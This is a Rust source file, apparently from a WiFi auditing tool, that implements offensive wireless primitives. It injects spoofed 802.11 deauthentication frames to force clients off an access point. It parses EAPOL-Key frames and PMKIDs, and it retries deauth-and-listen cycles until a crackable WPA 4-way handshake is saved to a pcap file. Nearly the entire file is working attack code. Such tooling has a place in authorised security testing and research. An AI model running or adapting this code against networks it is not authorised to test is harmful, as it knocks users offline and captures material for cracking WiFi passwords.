//! Offensive WiFi audit primitives: deauthentication injection and WPA/WPA2
//! 4-way handshake capture.
//!
//! The handshake capture follows the same algorithm used by `aircrack-ng`,
//! `bettercap` and `hcxdumptool` automation:
//!
//! 1. Lock the radio to the target AP's channel.
//! 2. Listen for EAPOL-Key frames and learn client MAC addresses from data frames.
//! 3. Optionally send a deauthentication burst to known clients (or broadcast if
//!    no client is known yet) to force a reconnection.
//! 4. Listen for a configurable window, validate the 4-way handshake message
//!    numbers/replay counters, and immediately retry the deauth/listen cycle if
//!    the handshake is still incomplete.
//!
//! This loop continues until a complete handshake is saved, the caller sets the
//! stop flag, or (optionally) a max attempt count is reached. It does **not**
//! give up after a single attempt or a hard-coded 15 second timeout.

use crate::error::AetherError;
use log::{debug, error, info, warn};
use pcap::{Active, Capture, PacketHeader};
use std::collections::{HashMap, HashSet};
use std::path::Path;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

const EAPOL_ETHERTYPE: u16 = 0x888e;
const DOT11_TYPE_MGMT: u8 = 0;
const DOT11_TYPE_DATA: u8 = 2;
const BROADCAST_MAC: [u8; 6] = [0xFF; 6];

/// Default listen window per attempt (seconds). After this window expires
/// without a complete handshake another deauth burst is sent.
pub const DEFAULT_LISTEN_WINDOW_MS: u64 = 3_000;
/// Default pause between a failed listen window and the next deauth burst.
pub const DEFAULT_RETRY_DELAY_MS: u64 = 250;
/// Default number of deauth frames per burst.
pub const DEFAULT_DEAUTH_COUNT: u32 = 5;
/// Delay between individual deauth frames within a burst.
const DEAUTH_FRAME_INTERVAL_MS: u64 = 40;

// ─────────────────────────────────────────────────
// EAPOL parsing / handshake validation
// ─────────────────────────────────────────────────

/// Parsed 802.11 EAPOL-Key frame belonging to a WPA 4-way handshake.
#[derive(Debug, Clone)]
pub struct EapolKeyFrame {
    pub bssid: [u8; 6],
    pub client: [u8; 6],
    /// True when the frame was sent by the AP (FromDS), false when sent by the STA (ToDS).
    pub from_ap: bool,
    /// 4-way handshake message number: 1, 2, 3, or 4 (0 if not determinable).
    pub message: u8,
    pub key_info: u16,
    pub replay_counter: u64,
    pub nonce: [u8; 32],
    pub mic: [u8; 16],
    /// PMKID KDE if present in an unencrypted EAPOL-Key M1 frame.
    pub pmkid: Option<[u8; 16]>,
}

/// Parsed fixed portion of an 802.11 frame.
struct Dot11Frame<'a> {
    frame_type: u8,
    to_ds: bool,
    from_ds: bool,
    addr1: [u8; 6],
    addr2: [u8; 6],
    addr3: [u8; 6],
    payload: &'a [u8],
}

fn to_mac(slice: &[u8]) -> Option<[u8; 6]> {
    if slice.len() < 6 {
        return None;
    }
    let mut out = [0u8; 6];
    out.copy_from_slice(&slice[..6]);
    Some(out)
}

pub fn format_mac(bytes: &[u8; 6]) -> String {
    format!(
        "{:02X}:{:02X}:{:02X}:{:02X}:{:02X}:{:02X}",
        bytes[0], bytes[1], bytes[2], bytes[3], bytes[4], bytes[5]
    )
}

pub fn format_mac_hex(bytes: &[u8; 6]) -> String {
    format!(
        "{:02X}{:02X}{:02X}{:02X}{:02X}{:02X}",
        bytes[0], bytes[1], bytes[2], bytes[3], bytes[4], bytes[5]
    )
}

fn is_unicast_mac(mac: &[u8; 6]) -> bool {
    (mac[0] & 0x01) == 0 && mac.iter().any(|&b| b != 0)
}

fn is_group_mac(mac: &[u8; 6]) -> bool {
    (mac[0] & 0x01) != 0
}

/// Strip a Radiotap header (or accept a raw 802.11 frame) and return the 802.11 bytes.
fn dot11_slice(data: &[u8]) -> Option<&[u8]> {
    if data.len() >= 8 && data[0] == 0 {
        let rt_len = u16::from_le_bytes([data[2], data[3]]) as usize;
        if rt_len >= 8 && rt_len <= data.len() {
            let candidate = &data[rt_len..];
            if candidate.len() >= 2 && ((candidate[0] >> 2) & 0x03) <= 2 {
                return Some(candidate);
            }
        }
    }
    // Fallback for linktypes that deliver bare 802.11 frames without Radiotap.
    if data.len() >= 24 && ((data[0] >> 2) & 0x03) <= 2 {
        Some(data)
    } else {
        None
    }
}

fn parse_dot11_frame(data: &[u8]) -> Option<Dot11Frame<'_>> {
    let dot11 = dot11_slice(data)?;
    if dot11.len() < 24 {
        return None;
    }

    let fc0 = dot11[0];
    let fc1 = dot11[1];
    let frame_type = (fc0 >> 2) & 0x03;
    let subtype = (fc0 >> 4) & 0x0F;
    let to_ds = (fc1 & 0x01) != 0;
    let from_ds = (fc1 & 0x02) != 0;
    let order = (fc1 & 0x80) != 0;

    let addr1 = to_mac(&dot11[4..10])?;
    let addr2 = to_mac(&dot11[10..16])?;
    let addr3 = to_mac(&dot11[16..22])?;

    let mut offset = 24usize;
    // 4-address (WDS) data frames carry an extra Address 4 field.
    if frame_type == DOT11_TYPE_DATA && to_ds && from_ds {
        offset += 6;
    }
    // QoS data frames have a 2-byte QoS Control field.
    if frame_type == DOT11_TYPE_DATA && (subtype & 0x08) != 0 {
        offset += 2;
    }
    // QoS data frames may also carry a 4-byte HT Control field when Order bit is set.
    if frame_type == DOT11_TYPE_DATA && (subtype & 0x08) != 0 && order {
        offset += 4;
    }
    if dot11.len() <= offset {
        return None;
    }

    Some(Dot11Frame {
        frame_type,
        to_ds,
        from_ds,
        addr1,
        addr2,
        addr3,
        payload: &dot11[offset..],
    })
}

/// Extract BSSID and client STA from any 802.11 management/data frame.
fn frame_bssid_client(data: &[u8]) -> Option<([u8; 6], Option<[u8; 6]>)> {
    let frame = parse_dot11_frame(data)?;
    match frame.frame_type {
        DOT11_TYPE_DATA => {
            if frame.to_ds && frame.from_ds {
                // WDS: not a standard infrastructure BSS client frame.
                return None;
            }
            let (bssid, client) = if frame.to_ds {
                (frame.addr1, frame.addr2) // STA -> AP
            } else if frame.from_ds {
                (frame.addr2, frame.addr1) // AP -> STA
            } else {
                (frame.addr3, frame.addr1) // IBSS / direct
            };
            if !is_unicast_mac(&bssid) {
                return None;
            }
            let client = if is_unicast_mac(&client) && client != bssid {
                Some(client)
            } else {
                None
            };
            Some((bssid, client))
        }
        DOT11_TYPE_MGMT => {
            if !is_unicast_mac(&frame.addr3) {
                return None;
            }
            // Association / auth frames: addr2 is usually the station.
            let client = if is_unicast_mac(&frame.addr2) && frame.addr2 != frame.addr3 {
                Some(frame.addr2)
            } else if is_unicast_mac(&frame.addr1) && frame.addr1 != frame.addr3 {
                Some(frame.addr1)
            } else {
                None
            };
            Some((frame.addr3, client))
        }
        _ => None,
    }
}

fn parse_pmkid_kde(key_data: &[u8]) -> Option<[u8; 16]> {
    let mut offset = 0usize;
    while offset + 2 <= key_data.len() {
        let tag = key_data[offset];
        let len = key_data[offset + 1] as usize;
        offset += 2;
        if offset + len > key_data.len() {
            break;
        }
        let ie = &key_data[offset..offset + len];
        // Vendor-specific KDE: DD 14 00 0F AC 04 <16-byte PMKID>
        if tag == 0xDD
            && ie.len() >= 20
            && ie[0] == 0x00
            && ie[1] == 0x0F
            && ie[2] == 0xAC
            && ie[3] == 0x04
        {
            let mut pmkid = [0u8; 16];
            pmkid.copy_from_slice(&ie[4..20]);
            return Some(pmkid);
        }
        offset += len;
    }
    None
}

/// Parse a raw Radiotap/802.11 frame as an EAPOL-Key frame.
///
/// Detects the LLC/SNAP encapsulation (`AA AA 03 00 00 00 88 8E`) manually
/// rather than relying on `ether proto 0x888e` BPF filters, which do not match
/// reliably on monitor-mode Radiotap interfaces.
pub fn parse_eapol_key_frame(data: &[u8]) -> Option<EapolKeyFrame> {
    let frame = parse_dot11_frame(data)?;
    if frame.frame_type != DOT11_TYPE_DATA {
        return None;
    }

    let payload = frame.payload;
    if payload.len() < 8 {
        return None;
    }
    // LLC/SNAP: DSAP=0xAA, SSAP=0xAA, Control=0x03, OUI(3), EtherType(2)
    if payload[0] != 0xAA || payload[1] != 0xAA || payload[2] != 0x03 {
        return None;
    }
    let ethertype = u16::from_be_bytes([payload[6], payload[7]]);
    if ethertype != EAPOL_ETHERTYPE {
        return None;
    }

    let eapol = &payload[8..];
    // EAPOL header (4 bytes) + fixed EAPOL-Key body (95 bytes).
    if eapol.len() < 99 {
        return None;
    }
    let eapol_type = eapol[1];
    if eapol_type != 3 {
        // Only EAPOL-Key frames carry the 4-way handshake.
        return None;
    }

    let body = &eapol[4..];
    let key_info = u16::from_be_bytes([body[1], body[2]]);
    // Bit 3: Key Type (1 = Pairwise, 0 = Group). The 4-way handshake is pairwise.
    if (key_info & 0x0008) == 0 {
        return None;
    }

    let replay_counter = u64::from_be_bytes(body[5..13].try_into().ok()?);
    let mut nonce = [0u8; 32];
    nonce.copy_from_slice(&body[13..45]);
    let mut mic = [0u8; 16];
    mic.copy_from_slice(&body[77..93]);
    let key_data_len = u16::from_be_bytes([body[93], body[94]]) as usize;
    let key_data = if body.len() > 95 {
        let end = (95 + key_data_len).min(body.len());
        &body[95..end]
    } else {
        &[][..]
    };

    let key_ack = (key_info & 0x0080) != 0;
    let key_mic = (key_info & 0x0100) != 0;
    let key_secure = (key_info & 0x0200) != 0;

    let message = if key_ack && !key_mic {
        1
    } else if key_ack && key_mic {
        3
    } else if !key_ack && key_mic && !key_secure {
        2
    } else if !key_ack && key_mic && key_secure {
        4
    } else {
        0
    };

    if message == 0 {
        return None;
    }

    let (bssid, client, from_ap) = if frame.to_ds && !frame.from_ds {
        (frame.addr1, frame.addr2, false)
    } else if frame.from_ds && !frame.to_ds {
        (frame.addr2, frame.addr1, true)
    } else if !frame.to_ds && !frame.from_ds {
        let bssid = frame.addr3;
        let client = if frame.addr1 != bssid {
            frame.addr1
        } else {
            frame.addr2
        };
        (bssid, client, message == 1 || message == 3)
    } else {
        // WDS frames are not typical for infrastructure EAPOL; best effort.
        (frame.addr1, frame.addr2, message == 1 || message == 3)
    };

    if !is_unicast_mac(&bssid) || !is_unicast_mac(&client) || bssid == client {
        return None;
    }

    // PMKID KDE is only readable in unencrypted key data (typically M1).
    let encrypted_key_data = (key_info & 0x1000) != 0;
    let pmkid = if encrypted_key_data {
        None
    } else {
        parse_pmkid_kde(key_data)
    };

    Some(EapolKeyFrame {
        bssid,
        client,
        from_ap,
        message,
        key_info,
        replay_counter,
        nonce,
        mic,
        pmkid,
    })
}

/// Per-client 4-way handshake state used to validate that we captured a
/// crackable handshake (M1+M2 with matching replay counter, or M2+M3).
#[derive(Debug, Default, Clone)]
struct HandshakeState {
    m1_replay: Option<u64>,
    m2_replay: Option<u64>,
    m3_replay: Option<u64>,
    m4_replay: Option<u64>,
    messages: [bool; 4],
}

impl HandshakeState {
    fn record(&mut self, frame: &EapolKeyFrame) {
        if (1..=4).contains(&frame.message) {
            self.messages[(frame.message - 1) as usize] = true;
        }
        match frame.message {
            1 => self.m1_replay = Some(frame.replay_counter),
            2 => self.m2_replay = Some(frame.replay_counter),
            3 => self.m3_replay = Some(frame.replay_counter),
            4 => self.m4_replay = Some(frame.replay_counter),
            _ => {}
        }
    }

    /// A crackable WPA 4-way handshake requires:
    /// - M1 + M2 with the same replay counter (ANonce + SNonce + MIC), or
    /// - M2 + M3 where M3's replay counter matches M2 (or M2 + 1).
    fn is_complete(&self) -> bool {
        if let (Some(m1), Some(m2)) = (self.m1_replay, self.m2_replay) {
            if m1 == m2 {
                return true;
            }
        }
        if let (Some(m2), Some(m3)) = (self.m2_replay, self.m3_replay) {
            if m3 == m2 || m3 == m2.wrapping_add(1) {
                return true;
            }
        }
        false
    }
}

// ─────────────────────────────────────────────────
// Deauthentication injection
// ─────────────────────────────────────────────────

/// Reusable raw-frame injector. Reuses one pcap handle instead of reopening
/// the interface for every frame.
pub struct DeauthInjector {
    cap: Capture<Active>,
    seq: u16,
}

impl DeauthInjector {
    pub fn open(interface_name: &str) -> Result<Self, AetherError> {
        let cap = Capture::from_device(interface_name)
            .map_err(|e| AetherError::CaptureError(e.to_string()))?
            .promisc(true)
            .snaplen(65535)
            .timeout(100)
            .open()
            .map_err(|e| {
                AetherError::CaptureError(format!(
                    "Failed to open '{}' for frame injection (monitor mode + root required): {}",
                    interface_name, e
                ))
            })?;
        Ok(Self { cap, seq: 0 })
    }

    fn next_seq(&mut self) -> u16 {
        let seq = self.seq & 0x0FFF;
        self.seq = (self.seq + 1) & 0x0FFF;
        seq
    }

    /// Send a deauthentication frame from `bssid` to `dst` (unicast client or broadcast).
    pub fn send_deauth(
        &mut self,
        dst: &[u8; 6],
        bssid: &[u8; 6],
        reason: u16,
    ) -> Result<(), AetherError> {
        let seq = self.next_seq();
        let frame = build_deauth_frame(dst, bssid, reason, seq);

        self.cap.sendpacket(&frame[..]).map_err(|e| {
            AetherError::CaptureError(format!("Failed to inject Deauth frame: {}", e))
        })?;

        debug!(
            "Injected Deauth frame DA={} SA/BSSID={} seq={}",
            format_mac(dst),
            format_mac(bssid),
            seq
        );
        Ok(())
    }

    pub fn send_broadcast_deauth(
        &mut self,
        bssid: &[u8; 6],
        reason: u16,
    ) -> Result<(), AetherError> {
        self.send_deauth(&BROADCAST_MAC, bssid, reason)
    }
}

/// Build a Radiotap + 802.11 Deauthentication frame.
fn build_deauth_frame(dst: &[u8; 6], bssid: &[u8; 6], reason: u16, sequence: u16) -> Vec<u8> {
    let mut frame = Vec::with_capacity(8 + 26);

    // Minimal Radiotap header (8 bytes)
    frame.extend_from_slice(&[0x00, 0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00]);

    // Frame Control: Management (type 0), Deauth (subtype 12) => 0xC0 0x00
    frame.push(0xC0);
    frame.push(0x00);

    // Duration
    frame.extend_from_slice(&[0x00, 0x00]);

    // Address 1: Destination (client or broadcast)
    frame.extend_from_slice(dst);

    // Address 2: Source (spoofed as BSSID)
    frame.extend_from_slice(bssid);

    // Address 3: BSSID
    frame.extend_from_slice(bssid);

    // Sequence Control: bits 4..15 are the sequence number, bits 0..3 fragment.
    let seq_ctrl = (sequence & 0x0FFF) << 4;
    frame.extend_from_slice(&seq_ctrl.to_le_bytes());

    // Reason code (little-endian). 7 = Class 3 frame received from nonassociated STA.
    frame.extend_from_slice(&reason.to_le_bytes());

    frame
}

/// Backwards-compatible helper: inject a single broadcast deauth frame.
pub fn inject_broadcast_deauth(interface_name: &str, bssid: &[u8; 6]) -> Result<(), AetherError> {
    let mut injector = DeauthInjector::open(interface_name)?;
    injector.send_broadcast_deauth(bssid, 7)
}

// ─────────────────────────────────────────────────
// Handshake capture / retry automation
// ─────────────────────────────────────────────────

/// Configuration for a handshake capture session.
#[derive(Debug, Clone)]
pub struct HandshakeCaptureConfig {
    pub interface_name: String,
    /// Target AP BSSID. `None` listens for any complete handshake (passive mode).
    pub bssid: Option<[u8; 6]>,
    /// Target channel to lock to, if known.
    pub channel: Option<u16>,
    pub output_pcap_path: String,
    /// Deauth frames sent per burst.
    pub deauth_count: u32,
    /// How long to listen after each deauth burst.
    pub listen_window: Duration,
    /// Pause between failed listen window and next deauth burst.
    pub retry_delay: Duration,
    /// Known client MACs to target with unicast deauth (learned clients are added automatically).
    pub initial_clients: Vec<[u8; 6]>,
    /// `Some(n)` stops after n attempts; `None` retries until complete or stopped.
    pub max_attempts: Option<u32>,
    /// When true, only listen and never inject deauth frames.
    pub passive: bool,
}

impl HandshakeCaptureConfig {
    pub fn new(interface_name: impl Into<String>, output_pcap_path: impl Into<String>) -> Self {
        Self {
            interface_name: interface_name.into(),
            bssid: None,
            channel: None,
            output_pcap_path: output_pcap_path.into(),
            deauth_count: DEFAULT_DEAUTH_COUNT,
            listen_window: Duration::from_millis(DEFAULT_LISTEN_WINDOW_MS),
            retry_delay: Duration::from_millis(DEFAULT_RETRY_DELAY_MS),
            initial_clients: Vec::new(),
            max_attempts: None,
            passive: false,
        }
    }
}

/// Live progress emitted from the capture worker.
#[derive(Debug, Clone)]
pub struct CaptureProgress {
    pub phase: String,
    pub message: String,
    pub progress: f32,
    pub attempt: u32,
    /// Union of 4-way handshake message numbers observed (1..=4).
    pub messages_seen: Vec<u8>,
    pub eapol_frames: u32,
    pub clients: Vec<String>,
    pub pmkid: Option<String>,
}

/// Result of a finished handshake capture session.
#[derive(Debug, Clone)]
pub struct HandshakeCaptureOutcome {
    pub complete: bool,
    /// Path of the written `.pcap`, or `None` if no EAPOL frames were saved.
    pub pcap_path: Option<String>,
    pub attempts: u32,
    pub eapol_frames: u32,
    pub messages_seen: Vec<u8>,
    pub clients: Vec<String>,
    pub pmkid: Option<String>,
}

struct CaptureStateData {
    target: Option<[u8; 6]>,
    trackers: HashMap<([u8; 6], [u8; 6]), HandshakeState>,
    clients: HashSet<[u8; 6]>,
    eapol_frames: u32,
    pmkid: Option<[u8; 16]>,
    complete: bool,
}

impl CaptureStateData {
    fn new(target: Option<[u8; 6]>, initial_clients: &[[u8; 6]]) -> Self {
        let mut clients = HashSet::new();
        if target.is_some() {
            for client in initial_clients {
                if Some(*client) != target && is_unicast_mac(client) {
                    clients.insert(*client);
                }
            }
        }
        Self {
            target,
            trackers: HashMap::new(),
            clients,
            eapol_frames: 0,
            pmkid: None,
            complete: false,
        }
    }

    /// Process one captured packet. Returns true when the packet is a matching
    /// EAPOL-Key frame that should be written to the output PCAP.
    fn process_packet(&mut self, data: &[u8]) -> bool {
        // Always learn client MACs for the target BSSID from any frame.
        if let Some((frame_bssid, Some(client))) = frame_bssid_client(data) {
            if Some(frame_bssid) == self.target
                && Some(client) != self.target
                && is_unicast_mac(&client)
                && !is_group_mac(&client)
            {
                self.clients.insert(client);
            }
        }

        let Some(frame) = parse_eapol_key_frame(data) else {
            return false;
        };
        if let Some(target) = self.target {
            if frame.bssid != target {
                return false;
            }
        }

        self.eapol_frames += 1;
        if self.pmkid.is_none() {
            if let Some(pmkid) = frame.pmkid {
                info!(
                    "Captured PMKID from {}: {}",
                    format_mac(&frame.bssid),
                    hex_encode(&pmkid)
                );
                self.pmkid = Some(pmkid);
            }
        }

        let state = self
            .trackers
            .entry((frame.bssid, frame.client))
            .or_default();
        state.record(&frame);
        let complete = state.is_complete();
        debug!(
            "EAPOL M{} from {} (client {}, replay {}, complete={})",
            frame.message,
            format_mac(&frame.bssid),
            format_mac(&frame.client),
            frame.replay_counter,
            complete
        );
        if complete {
            self.complete = true;
        }
        true
    }

    fn messages_seen(&self) -> Vec<u8> {
        let mut seen = [false; 4];
        for state in self.trackers.values() {
            for i in 0..4 {
                seen[i] |= state.messages[i];
            }
        }
        (1..=4u8).filter(|m| seen[(m - 1) as usize]).collect()
    }

    fn client_list(&self) -> Vec<[u8; 6]> {
        let mut list: Vec<[u8; 6]> = self.clients.iter().copied().collect();
        list.sort();
        list
    }

    fn client_strings(&self) -> Vec<String> {
        self.client_list().iter().map(format_mac).collect()
    }
}

fn hex_encode(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{:02x}", b)).collect()
}

fn open_monitor_capture(interface_name: &str) -> Result<Capture<Active>, AetherError> {
    let make_inactive = || -> Result<pcap::Capture<pcap::Inactive>, AetherError> {
        Capture::from_device(interface_name)
            .map_err(|e| AetherError::CaptureError(e.to_string()))
            .map(|c| {
                c.promisc(true)
                    .snaplen(65535)
                    .immediate_mode(true)
                    .timeout(100)
            })
    };

    #[cfg(not(windows))]
    let cap = {
        match make_inactive()?.rfmon(true).open() {
            Ok(c) => c,
            Err(rfmon_err) => {
                warn!(
                    "rfmon(true) failed on '{}': {}. Trying already-monitor open.",
                    interface_name, rfmon_err
                );
                make_inactive()?.open().map_err(|e| {
                    AetherError::CaptureError(format!(
                        "Failed to open capture on '{}': {}. Ensure monitor mode and root privileges.",
                        interface_name, e
                    ))
                })?
            }
        }
    };
    #[cfg(windows)]
    let cap = make_inactive()?.open().map_err(|e| {
        AetherError::CaptureError(format!(
            "Failed to open capture on '{}': {}",
            interface_name, e
        ))
    })?;

    cap.setnonblock()
        .map_err(|e| AetherError::CaptureError(format!("Failed to set non-blocking mode: {}", e)))
}

/// Poll a bounded batch of packets from the capture handle and persist any
/// matching EAPOL frames to the savefile.
fn poll_packets(
    cap: &mut Capture<Active>,
    state: &mut CaptureStateData,
    savefile: &mut Option<pcap::Savefile>,
    output_path: &str,
    max_packets: usize,
    interface_name: &str,
) -> Result<usize, AetherError> {
    let mut processed = 0usize;

    for _ in 0..max_packets {
        match cap.next_packet() {
            Ok(packet) => {
                let header: PacketHeader = *packet.header;
                let should_save = state.process_packet(packet.data);
                let saved_data = if should_save {
                    Some(packet.data.to_vec())
                } else {
                    None
                };
                // `packet` is no longer used after this point; persist outside its borrow.
                if let Some(data) = saved_data {
                    if savefile.is_none() {
                        let sf = cap.savefile(output_path).map_err(|e| {
                            AetherError::CaptureError(format!(
                                "Failed to create pcap savefile '{}': {}",
                                output_path, e
                            ))
                        })?;
                        *savefile = Some(sf);
                    }
                    if let Some(sf) = savefile.as_mut() {
                        let pkt = pcap::Packet {
                            header: &header,
                            data: &data,
                        };
                        sf.write(&pkt);
                        let _ = sf.flush();
                    }
                }
                processed += 1;
                if state.complete {
                    break;
                }
            }
            Err(pcap::Error::TimeoutExpired) => break,
            Err(pcap::Error::IoError(_)) => {
                // Transient read error (e.g. USB adapter hiccup): keep trying.
                std::thread::sleep(Duration::from_millis(5));
                break;
            }
            Err(e) => {
                error!("Capture error on '{}': {}", interface_name, e);
                return Err(AetherError::CaptureError(format!(
                    "Capture error on '{}': {}",
                    interface_name, e
                )));
            }
        }
    }

    Ok(processed)
}

/// Sleep in short slices so stop requests cancel promptly.
fn sleep_interruptible(duration: Duration, stop_flag: &AtomicBool) {
    let deadline = Instant::now() + duration;
    while Instant::now() < deadline && !stop_flag.load(Ordering::Relaxed) {
        let remaining = deadline.saturating_duration_since(Instant::now());
        std::thread::sleep(remaining.min(Duration::from_millis(25)));
    }
}

fn build_progress(
    phase: &str,
    attempt: u32,
    progress: f32,
    message: String,
    state: &CaptureStateData,
) -> CaptureProgress {
    CaptureProgress {
        phase: phase.to_string(),
        message,
        progress: progress.clamp(0.0, 1.0),
        attempt,
        messages_seen: state.messages_seen(),
        eapol_frames: state.eapol_frames,
        clients: state.client_strings(),
        pmkid: state.pmkid.map(|p| hex_encode(&p)),
    }
}

/// Execute a WPA 4-way handshake capture with automatic deauth/listen retries.
///
/// `on_progress` is invoked throughout the session for UI status updates.
pub fn capture_handshake<F>(
    cfg: HandshakeCaptureConfig,
    stop_flag: Arc<AtomicBool>,
    mut on_progress: F,
) -> Result<HandshakeCaptureOutcome, AetherError>
where
    F: FnMut(CaptureProgress),
{
    if let Some(parent) = Path::new(&cfg.output_pcap_path).parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent).ok();
        }
    }

    if !cfg.passive && cfg.bssid.is_none() {
        return Err(AetherError::CommandFailed {
            command: "capture_handshake".into(),
            detail: "An active handshake capture requires a target BSSID.".into(),
        });
    }

    let mut cap = open_monitor_capture(&cfg.interface_name)?;
    let mut injector = if cfg.passive {
        None
    } else {
        Some(DeauthInjector::open(&cfg.interface_name)?)
    };

    let mut state = CaptureStateData::new(cfg.bssid, &cfg.initial_clients);
    let mut savefile: Option<pcap::Savefile> = None;

    if let Some(ch) = cfg.channel {
        if let Err(e) = super::packet_sniffer::tune_channel(&cfg.interface_name, ch) {
            warn!(
                "Failed to tune '{}' to channel {}: {}",
                cfg.interface_name, ch, e
            );
        }
    }

    let mut attempt: u32 = 0;

    if cfg.passive {
        on_progress(build_progress(
            "capturing",
            0,
            0.3,
            format!(
                "Passive EAPOL listener armed on {} — waiting for any complete 4-way handshake...",
                cfg.interface_name
            ),
            &state,
        ));

        let mut last_emit = Instant::now();
        while !stop_flag.load(Ordering::Relaxed) && !state.complete {
            let processed = poll_packets(
                &mut cap,
                &mut state,
                &mut savefile,
                &cfg.output_pcap_path,
                128,
                &cfg.interface_name,
            )?;
            if state.complete || stop_flag.load(Ordering::Relaxed) {
                break;
            }
            if last_emit.elapsed() >= Duration::from_millis(750) {
                let seen = state.messages_seen();
                let msg = format!(
                    "Listening for handshake... EAPOL frames: {}{}",
                    state.eapol_frames,
                    if seen.is_empty() {
                        String::new()
                    } else {
                        format!(
                            " · seen {}",
                            seen.iter()
                                .map(|m| format!("M{}", m))
                                .collect::<Vec<_>>()
                                .join(", ")
                        )
                    }
                );
                on_progress(build_progress(
                    "capturing",
                    0,
                    0.35 + 0.1 * seen.len() as f32,
                    msg,
                    &state,
                ));
                last_emit = Instant::now();
            }
            if processed == 0 {
                std::thread::sleep(Duration::from_millis(20));
            }
        }
    } else {
        let target = cfg.bssid.expect("validated above");

        while !stop_flag.load(Ordering::Relaxed) && !state.complete {
            attempt = attempt.saturating_add(1);
            if let Some(max) = cfg.max_attempts {
                if max > 0 && attempt > max {
                    break;
                }
            }

            // Re-assert channel lock at the start of every attempt (cheap, ensures
            // we are never off-channel while injecting / listening).
            if let Some(ch) = cfg.channel {
                let _ = super::packet_sniffer::tune_channel(&cfg.interface_name, ch);
            }

            let clients = state.client_list();
            let count = cfg.deauth_count.max(1);
            let client_desc = if clients.is_empty() {
                "broadcast".to_string()
            } else {
                let names = clients
                    .iter()
                    .take(4)
                    .map(format_mac)
                    .collect::<Vec<_>>()
                    .join(", ");
                if clients.len() > 4 {
                    format!("{} clients ({}, …)", clients.len(), names)
                } else {
                    format!("{} client(s) ({})", clients.len(), names)
                }
            };

            on_progress(build_progress(
                "deauth",
                attempt,
                0.35,
                format!(
                    "Attempt {}: sending {} deauth frame(s) via {} → {}",
                    attempt,
                    count,
                    client_desc,
                    format_mac(&target)
                ),
                &state,
            ));

            if let Some(ref mut injector) = injector {
                for i in 0..count {
                    if stop_flag.load(Ordering::Relaxed) {
                        break;
                    }
                    // Prefer unicast deauth to known clients; broadcast only as fallback.
                    let dst = if clients.is_empty() {
                        BROADCAST_MAC
                    } else {
                        clients[(i as usize) % clients.len()]
                    };
                    // Alternate reason codes (7 = class 3, 1 = unspecified) — some
                    // clients/APs handle one better than the other.
                    let reason = if i % 2 == 1 { 1 } else { 7 };
                    injector.send_deauth(&dst, &target, reason).map_err(|e| {
                        AetherError::CaptureError(format!(
                            "Deauth injection failed on attempt {}, frame {}/{}: {}",
                            attempt,
                            i + 1,
                            count,
                            e
                        ))
                    })?;
                    if i + 1 < count {
                        sleep_interruptible(
                            Duration::from_millis(DEAUTH_FRAME_INTERVAL_MS),
                            &stop_flag,
                        );
                    }
                }
            }

            if stop_flag.load(Ordering::Relaxed) {
                break;
            }

            let window = cfg.listen_window.max(Duration::from_millis(500));
            on_progress(build_progress(
                "capturing",
                attempt,
                0.5,
                format!(
                    "Attempt {}: listening {:.1}s for 4-way handshake from {} (auto-retry armed)...",
                    attempt,
                    window.as_secs_f32(),
                    format_mac(&target)
                ),
                &state,
            ));

            let listen_start = Instant::now();
            let mut last_emit = Instant::now();
            while listen_start.elapsed() < window {
                if stop_flag.load(Ordering::Relaxed) || state.complete {
                    break;
                }

                let processed = poll_packets(
                    &mut cap,
                    &mut state,
                    &mut savefile,
                    &cfg.output_pcap_path,
                    128,
                    &cfg.interface_name,
                )?;

                if state.complete || stop_flag.load(Ordering::Relaxed) {
                    break;
                }

                if last_emit.elapsed() >= Duration::from_millis(400) {
                    let seen = state.messages_seen();
                    let remaining = window.saturating_sub(listen_start.elapsed());
                    let seen_txt = if seen.is_empty() {
                        "none yet".to_string()
                    } else {
                        seen.iter()
                            .map(|m| format!("M{}", m))
                            .collect::<Vec<_>>()
                            .join(", ")
                    };
                    on_progress(build_progress(
                        "capturing",
                        attempt,
                        0.5 + 0.08 * seen.len() as f32,
                        format!(
                            "Attempt {}: listening ({:.1}s left) · handshake messages: {} · EAPOL frames: {}",
                            attempt,
                            remaining.as_secs_f32(),
                            seen_txt,
                            state.eapol_frames
                        ),
                        &state,
                    ));
                    last_emit = Instant::now();
                }

                if processed == 0 {
                    let remaining = window.saturating_sub(listen_start.elapsed());
                    if remaining.is_zero() {
                        break;
                    }
                    std::thread::sleep(remaining.min(Duration::from_millis(20)));
                }
            }

            if state.complete || stop_flag.load(Ordering::Relaxed) {
                break;
            }

            let seen = state.messages_seen();
            let seen_txt = if seen.is_empty() {
                "none".to_string()
            } else {
                seen.iter()
                    .map(|m| format!("M{}", m))
                    .collect::<Vec<_>>()
                    .join(", ")
            };
            on_progress(build_progress(
                "waiting",
                attempt,
                0.6 + 0.08 * seen.len() as f32,
                format!(
                    "Attempt {}: handshake incomplete (seen: {}) — retrying deauth in {}ms...",
                    attempt,
                    seen_txt,
                    cfg.retry_delay.as_millis()
                ),
                &state,
            ));
            sleep_interruptible(cfg.retry_delay, &stop_flag);
        }
    }

    if let Some(ref mut sf) = savefile {
        let _ = sf.flush();
    }

    let outcome = HandshakeCaptureOutcome {
        complete: state.complete,
        pcap_path: if savefile.is_some() {
            Some(cfg.output_pcap_path.clone())
        } else {
            None
        },
        attempts: attempt,
        eapol_frames: state.eapol_frames,
        messages_seen: state.messages_seen(),
        clients: state.client_strings(),
        pmkid: state.pmkid.map(|p| hex_encode(&p)),
    };

    if outcome.complete {
        let path = outcome
            .pcap_path
            .clone()
            .unwrap_or_else(|| cfg.output_pcap_path.clone());
        let messages = outcome
            .messages_seen
            .iter()
            .map(|m| format!("M{}", m))
            .collect::<Vec<_>>()
            .join("+");
        on_progress(build_progress(
            "complete",
            attempt,
            1.0,
            format!(
                "WPA 4-way handshake captured ({}) after {} attempt(s) — saved to {}",
                messages, attempt, path
            ),
            &state,
        ));
    }

    Ok(outcome)
}

/// Listen passively (no deauth) and save the first complete handshake found on
/// the interface. Runs until stopped or complete.
pub fn capture_and_save_eapol(
    interface_name: &str,
    output_pcap_path: &str,
    stop_flag: Arc<AtomicBool>,
) -> Result<HandshakeCaptureOutcome, AetherError> {
    let mut cfg = HandshakeCaptureConfig::new(interface_name, output_pcap_path);
    cfg.passive = true;
    capture_handshake(cfg, stop_flag, |_| {})
}

// ─────────────────────────────────────────────────
// Tests
// ─────────────────────────────────────────────────

